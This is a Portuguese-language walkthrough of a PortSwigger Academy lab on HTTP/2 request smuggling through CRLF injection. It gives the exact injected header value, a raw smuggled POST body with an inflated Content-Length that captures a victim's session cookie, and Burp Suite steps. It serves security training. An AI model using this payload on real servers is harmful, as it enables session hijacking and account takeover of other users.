# Lab 13 — HTTP/2 request smuggling via CRLF injection

**Nível:** Expert  
**URL:** https://portswigger.net/web-security/request-smuggling/advanced/lab-http2-request-smuggling-via-crlf-injection  
**Categoria:** HTTP Request Smuggling

## Objetivo
Usar CRLF injection em um header HTTP/2 para smugglar uma requisição e capturar o cookie de sessão da vítima através do histórico de buscas.

## Vulnerabilidade
**CRLF Injection via HTTP/2**: Headers HTTP/2 são binários — `\r\n` dentro de um valor não é interpretado como delimitador no protocolo HTTP/2. Porém, quando o front-end faz downgrade para HTTP/1.1, insere `\r\n` literal entre headers. Um `\r\n` injetado no valor de um header HTTP/2 vira um delimitador de header no HTTP/1.1 resultante, efetivamente injetando `Transfer-Encoding: chunked` como header separado.

## Configuração do Burp Suite
- Protocolo: **HTTP/2** no Inspector
- Use o **Inspector** (não o editor de texto raw) para adicionar o header com CRLF
- Para inserir newline real no valor do header: pressione **Shift+Enter** no campo valor
- NÃO use `\r\n` literal como texto — deve ser bytes reais de newline

## Passos para resolver
1. Configure protocolo HTTP/2 no Inspector
2. Adicione novo header via Inspector:
   - Nome: `foo`
   - Valor: `bar` + **Shift+Enter** + `Transfer-Encoding: chunked`
3. No corpo da requisição, cole o payload abaixo
4. Envie a requisição
5. Atualize a página principal imediatamente após
6. Acesse `/my-account` ou a função de histórico de buscas
7. O cookie da vítima estará nos resultados de busca refletidos → use-o para autenticar como vítima

## Payload HTTP Raw

### Header a adicionar via Inspector do Burp:
- **Nome:** `foo`
- **Valor** (pressionar Shift+Enter entre as linhas):
  ```
  bar
  Transfer-Encoding: chunked
  ```

### Corpo da requisição:
```
0

POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=SUA-SESSAO
Content-Length: 800

search=test
```

*(O Content-Length: 800 é inflado para absorver a próxima requisição da vítima)*

## Por que funciona
1. **No HTTP/2:** o header `foo` tem valor `bar\nTransfer-Encoding: chunked` — válido em HTTP/2 (newlines em valores são permitidos no framing binário)
2. **No downgrade para HTTP/1.1:** o front-end converte o header e o `\n` vira `\r\n` delimitador real:
   ```http
   foo: bar
   Transfer-Encoding: chunked
   ```
3. O back-end agora tem `Transfer-Encoding: chunked` como header legítimo
4. O back-end processa o corpo como chunked: chunk `0` termina a requisição externa
5. O `POST / HTTP/1.1\r\nCookie: session=SUA-SESSAO\r\nContent-Length: 800\r\n\r\nsearch=test` fica no socket
6. `Content-Length: 800` é maior que `search=test` — o back-end aguarda mais bytes
7. A próxima requisição da vítima (com seu Cookie, User-Agent, etc.) preenche os bytes esperados
8. O back-end armazena no histórico: `search=test[INICIO-DA-REQUISICAO-DA-VITIMA]`
9. O histórico de buscas reflete o `Cookie: session=VITIMA` — que você copia e usa

**Nota:** A sessão que você coloca no payload smugglado (`Cookie: session=SUA-SESSAO`) é necessária para que o POST de busca seja autenticado e apareça no seu histórico, onde você verá o conteúdo capturado.
